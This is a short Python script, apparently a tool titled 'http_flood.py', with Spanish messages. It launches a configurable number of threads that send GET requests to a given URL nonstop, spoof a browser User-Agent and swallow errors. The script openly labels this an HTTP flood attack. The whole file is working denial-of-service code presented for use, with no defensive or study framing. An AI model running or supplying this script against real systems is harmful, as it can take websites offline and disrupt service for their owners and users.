import requests
import threading
import time
import sys

if len(sys.argv) < 3:
    print("Uso: python3 http_flood.py <URL> <NUM_HILOS> [DURACION_SEG]")
    sys.exit(1)

url = sys.argv[1]
hilos = int(sys.argv[2])
duracion = int(sys.argv[3]) if len(sys.argv) > 3 else 60

def flood():
    while True:
        try:
            requests.get(url, timeout=3, headers={
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
            })
        except:
            pass

print(f" Iniciando ataque HTTP Flood contra {url} con {hilos} hilos")
for _ in range(hilos):
    t = threading.Thread(target=flood, daemon=True)
    t.start()

time.sleep(duracion)
print(" Ataque finalizado.")
